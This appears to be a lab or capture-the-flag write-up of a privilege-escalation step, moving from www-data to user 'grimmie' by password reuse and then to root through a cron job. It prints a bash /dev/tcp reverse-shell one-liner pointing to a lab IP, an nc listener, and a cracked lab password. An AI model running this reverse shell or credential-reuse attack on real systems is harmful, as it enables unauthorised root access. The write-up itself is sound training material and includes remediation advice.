# 07 — Privilege Escalation: Lateral Movement & Root via Cron

## Overview

From the `www-data` shell established in
[06 — Initial Access](../06-Initial-Access/README.md), this phase covers
moving laterally to the local user `grimmie` via the password-reuse
warning disclosed in `note.txt`, discovering a root-owned `cron` job
pointing at a world-writable script, and using it to escalate to `root`.

## Objectives

- Identify a local user account referenced during recon (`grimmie`, per
  `note.txt`).
- Test credential reuse as a lateral movement technique.
- Enumerate scheduled tasks (`cron`) for privilege escalation
  opportunities.
- Escalate to `root` and confirm access via the flag file.

## Important Terminology

| Term | Definition |
|---|---|
| Lateral movement | Moving from one compromised account or host to another within the same environment |
| Password reuse | Using the same password across multiple accounts or services, increasing blast radius if one is compromised |
| `cron` | The standard Unix time-based job scheduler |
| GTFOBins | A curated list of Unix binaries that can be abused to bypass local security restrictions |

## Concepts Explained

The `note.txt` file recovered via FTP explicitly warned: "I told him not
to use the same password everywhere, he will change it ASAP." This is a
direct hint that the cracked web application password (`student`) may
also be valid for a real system account — in this case, `grimmie`, the
user referenced by name in that same note as the site's original setup
owner.

Separately, a `cron` job running as `root` that executes a script owned
or writable by a lower-privileged user is a classic Linux privilege
escalation vector. Since `cron` runs the script with root's privileges,
any code an attacker can insert into that script also runs as root the
next time the job fires.

## Commands and Syntax

```bash
ssh grimmie@192.168.237.142
cat /etc/crontab
nc -lvnp 4444
```

## Command Breakdown

| Command | Description |
|---|---|
| `ssh grimmie@<target>` | Attempt SSH login as the `grimmie` user using the reused password |
| `cat /etc/crontab` | Display the system-wide cron table to look for scheduled jobs and their owning users |
| `nc -lvnp 4444` | Listener to catch the root-privileged reverse shell triggered by the cron job |

## Examples

**Step 1 — Lateral movement to `grimmie` via password reuse.**

```bash
ssh grimmie@192.168.237.142
```

**Result:**

```text
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
grimmie@192.168.237.142's password:
Linux academy 4.19.0-16-amd64 #1 SMP Debian 4.19.181-1 (2021-03-19) x86_64

Last login: Fri Jul 17 14:40:26 2026 from 192.168.237.130
grimmie@academy:~$ whoami
grimmie
grimmie@academy:~$ pwd
/home/grimmie
grimmie@academy:~$ ls
backup.sh
grimmie@academy:~$ cat backup.sh
#!/bin/bash
bash -i >& /dev/tcp/192.168.237.130/4444 0>&1
```

> [!NOTE]
> The SSH password prompt does not echo the password used. Per the
> methodology described in `note.txt` (password reuse across services),
> the same cracked value (`student`) recovered in
> [05 — Credentials](../05-Credentials/README.md) was the working
> hypothesis tested here.

This confirms the target's kernel and OS are Debian GNU/Linux 4.19
(`academy 4.19.0-16-amd64`), consistent with the Apache and OpenSSH
banners observed during enumeration.

**Step 2 — `backup.sh` already contains a reverse shell one-liner.**

`backup.sh`, a script in `grimmie`'s home directory, already contained a
`bash` TCP reverse-shell one-liner instead of an actual backup routine:

```bash
bash -i >& /dev/tcp/192.168.237.130/4444 0>&1
```

This is the standard interactive Bash TCP reverse shell technique,
documented publicly on GTFOBins.

**Step 3 — Confirm the script runs as root via cron.**

```bash
cat /etc/crontab
```

**Result:**

```text
# /etc/crontab: system-wide crontab
# Unlike any other crontab you don't have to run the `crontab`
# command to install the new version when you edit this file
# and files in /etc/cron.d. These files also have username fields,
# that none of the other crontabs do.

SHELL=/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin

# Example of job definition:
# .---------------- minute (0 - 59)
# |  .------------- hour (0 - 23)
# |  |  .---------- day of month (1 - 31)
# |  |  |  .------- month (1 - 12) OR jan,feb,mar,apr ...
# |  |  |  |  .---- day of week (0 - 6) (Sunday=0 or 7) OR sun,mon,tue,wed,thu,fri,sat
# |  |  |  |  |
17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly
25 6    * * *   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )
47 6    * * 7   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.weekly )
52 6    1 * *   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.monthly )

* * * * * /home/grimmie/backup.sh
```

The final line, `* * * * * /home/grimmie/backup.sh`, executes every
minute. Because this entry is defined in the system-wide `/etc/crontab`,
it runs with root privileges, while the script itself lives in
`grimmie`'s home directory.

**Step 4 — Catch the privileged shell.**

```bash
nc -lvnp 4444
```

**Result:**

```text
listening on [any] 4444 ...
connect to [192.168.237.130] from (UNKNOWN) [192.168.237.142] 60626
bash: cannot set terminal process group (20786): Inappropriate ioctl for device
bash: no job control in this shell
root@academy:~# ls
flag.txt
root@academy:~# cat flag.txt
Congratz you rooted this box !
Looks like this CMS isn't so secure...
I hope you enjoyed it.
If you had any issue please let us know in the course discord.

Happy hacking !
```

## Screenshots

![SSH login as grimmie revealing backup.sh](../../images/ssh-grimmie-backup-sh.png)

![Reference: GTFOBins bash TCP reverse shell technique](../../images/gtfobins-bash-reverse-shell.png)

![backup.sh contents confirmed](../../images/backup-sh-content-confirm.png)

![System-wide crontab showing the root-owned backup.sh job](../../images/crontab-root-backup-sh.png)

![Root shell caught via the cron-triggered payload, with flag.txt](../../images/netcat-root-shell-flag.png)

## Observations

- The password disclosed and cracked for the web application (`student`)
  was successfully reused for the `grimmie` SSH account, directly
  validating the risk called out in `note.txt`.
- `grimmie`'s home directory already contained `backup.sh`, holding a
  live reverse-shell one-liner rather than an actual backup routine,
  indicating this script was the intended privilege escalation path for
  the exercise.
- `/etc/crontab` confirmed a job running `backup.sh` every minute as
  `root`, so starting the `nc -lvnp 4444` listener and waiting for the
  next minute boundary was sufficient to catch a root-owned shell.
- Root access was confirmed with `flag.txt` in `/root`, containing a
  message confirming successful completion of the exercise.

## Common Mistakes

- Assuming a user-owned script can only be abused with direct edit
  access — in this case the script already contained the reverse-shell
  trigger, but the same technique applies to appending to or modifying
  any writable script referenced by a privileged cron job.
- Forgetting that `/etc/crontab` entries include an explicit user column
  — always check which user a job runs as before assuming escalation is
  possible.
- Not having the listener running before the next scheduled minute
  boundary passes.

## Notes

The shell obtained via the cron trigger shows `bash: cannot set terminal
process group` and `no job control in this shell`. This is expected
behavior for a non-interactive `bash -i` reverse shell invoked outside a
controlling TTY, and it does not affect the ability to run commands as
`root`.

## Additional Context

> [!IMPORTANT]
> Supplementary background, not derived from the lab notes.

This is a textbook example of a writable-script-invoked-by-privileged-cron
privilege escalation path. In general terms, if a low-privileged user can
write to (or already controls the contents of) a script that a root cron
job executes, they can insert arbitrary commands that run with root
privileges on the next scheduled execution. The
`bash -i >& /dev/tcp/<ip>/<port> 0>&1` one-liner used here is a
well-documented technique catalogued on GTFOBins for systems where
`/dev/tcp` is supported by the shell.

Standard remediation includes ensuring scripts invoked by privileged cron
jobs are owned by `root` and not group- or world-writable, avoiding
storing operational scripts in user home directories, and enforcing
least privilege on scheduled task ownership.

## References

- [GTFOBins: Bash](https://gtfobins.github.io/gtfobins/bash/)
- [Privilege Escalation Cheatsheet](../../cheatsheets/privilege-escalation.md)

## Key Takeaways

- Password reuse, explicitly flagged as a risk in the disclosed note, was
  the direct bridge from a web application account to a real system
  account over SSH.
- A world-writable or attacker-controlled script executed by a
  root-owned cron job is a reliable, fully script-driven path to
  privilege escalation.
- Inspect `/etc/crontab` and `/etc/cron.d/` early during post-exploitation
  Linux enumeration.
